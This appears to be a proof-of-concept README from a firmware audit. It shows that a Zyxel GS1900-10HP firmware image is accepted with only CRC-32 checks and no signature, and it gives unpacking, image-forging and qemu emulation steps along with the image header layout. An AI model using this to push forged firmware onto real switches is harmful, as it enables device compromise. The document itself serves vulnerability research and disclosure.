# PoC — Zyxel GS1900-10HP V2.90(AAZI.4)C0 (B03-08): firmware accepted without a signature

All steps are offline and read-only with respect to the firmware file; scratch goes to a
directory that is deleted afterwards. Tested on the analysis server (2026-12-29):

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH          # unzip, unsquashfs, pyelftools
FW="/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_03/zyxel/GS1900-10HP_2.90(AAZI.4)C0.zip"
W=_work/poc; mkdir -p $W/bin $W/img $W/shim

# 1. unpack: ZIP -> .bix -> gzip kernel -> CPIO initramfs -> sqfs.img / modsqfs.img (SquashFS 3.1, magic "qshs")
gcc -shared -fPIC -O2 poc/mixed_uncompress.c -llzma -lz -o $W/mixed.so     # zlib uncompress() that also decodes LZMA-alone blocks
python3 -I poc/unpack.py "$FW" $W/unpack $W/mixed.so                       # -> $W/unpack/rootfs/{lib,etc,sqfs,...}
RF=$W/unpack/rootfs
BIX=$(ls $W/unpack/_unzip_tmp/*/*.bix)

# 2. forge: 8 test images derived from the vendor .bix (only CRC-32 fields are recomputed; no key exists)
python3 -I poc/imageforge.py "$BIX" $W/img            # -> $W/img/0*.bix + forge_summary.txt

# 3. Level 2 driver: scratch copy of httpupload.cgi whose main() prints the verdicts of the unmodified
#    sal_sys_fwImageCrc32_check / sal_sys_fwImageVer_check (libsal.so.0.0) for every argv path
python3 -I poc/make_l2_harness.py $RF/sqfs/home/web/cgi-bin/httpupload.cgi $W/httpupload_harness.cgi
chmod 755 $W/httpupload_harness.cgi

# 4a. run with the vendor libraries as shipped (config database absent -> Ver_check returns -1)
bash poc/run_l2.sh $RF $W/httpupload_harness.cgi $W/img

# 4b. run with a stand-in board table (scratch copy of libsal.so.0.0, only sal_sys_boardConf_get replaced)
python3 -I poc/make_boardconf_shim.py $RF/sqfs/lib/libsal.so.0.0 $W/shim/libsal.so.0.0
L2_LIBSAL=$W/shim/libsal.so.0.0 bash poc/run_l2.sh $RF $W/httpupload_harness.cgi $W/img
```

Expected (4b, see `l2_run_B_boardconf_standin.txt`): `01_vendor 0x0/0x0`, `02_bitflip_nocrc 0x2c/0x0`,
`03_forged 0x0/0x0`, `04_forged_hdrwrong 0x2c/0x2c`, `05_badmagic 0x2d/0x2d`, `06_version_spoof 0x0/0x0`,
`07_downgrade 0x0/0x30`, `08_model_spoof 0x0/0x30`.

## Files

| file | purpose |
|---|---|
| `unpack.py`, `mixed_uncompress.c` | unpack the release; prints the `.bix` header words and CRC-32 values |
| `imageforge.py` | `restamp()` (recompute header + data CRC-32), Python model of the magic/CRC check, writes the 8 test images |
| `forge_output.txt` | captured output of `imageforge.py` (sizes, sha256 prefixes, predicted verdicts) |
| `make_l2_harness.py` | builds the driver copy (282-byte stub over `main` @0x4082dc; ELF entry and libraries untouched) |
| `make_boardconf_shim.py` | scratch `libsal.so.0.0` whose `sal_sys_boardConf_get` @0x234c0 returns `V2.90(AAZI.4)` (64-byte body, verifier functions untouched) |
| `run_l2.sh` | `bwrap --unshare-all` jail + `qemu-mips`; optional `L2_LIBSAL=<patched libsal>` |
| `l2_run_A_as_shipped.txt`, `l2_run_B_boardconf_standin.txt` | captured qemu-mips output of runs 4a / 4b |
| `mips_annot.py`, `dis/*.txt` | `llvm-objdump` listings with GOT slots resolved to imported functions / string literals (assembly cross-reference for the IDA Hex-Rays pseudocode screenshots) |

## Image format (runtime-*.bix)

```
0x00 u32 magic 0x83800000 | 0x04 u32 header CRC32 (zlib.crc32 of bytes 0x00..0x3F with 0x04..0x07 zeroed)
0x08 u32 timestamp        | 0x0C u32 data length (file size - 64)
0x10 u32 load address     | 0x14 u32 entry point
0x18 u32 data CRC32 (zlib.crc32 of bytes 0x40 .. 0x40+data length)   <- recomputable by anyone
0x1C OS=5, CPU=5, type=2, compression=1 | 0x20 "V2.90.4"
0x40 gzip(kernel + initramfs) ... 545-byte trailer "VERS\nV2.90(AAZI.4) | 11/11/2026\n..."
```

Return codes of the vendor checker: `0` accepted, `0x2d` wrong magic (web: "Invalid image signature"),
`0x2c` CRC mismatch ("Invalid CRC check"), `0x30` model/version mismatch ("Device only can support
firmware from %s and later version").
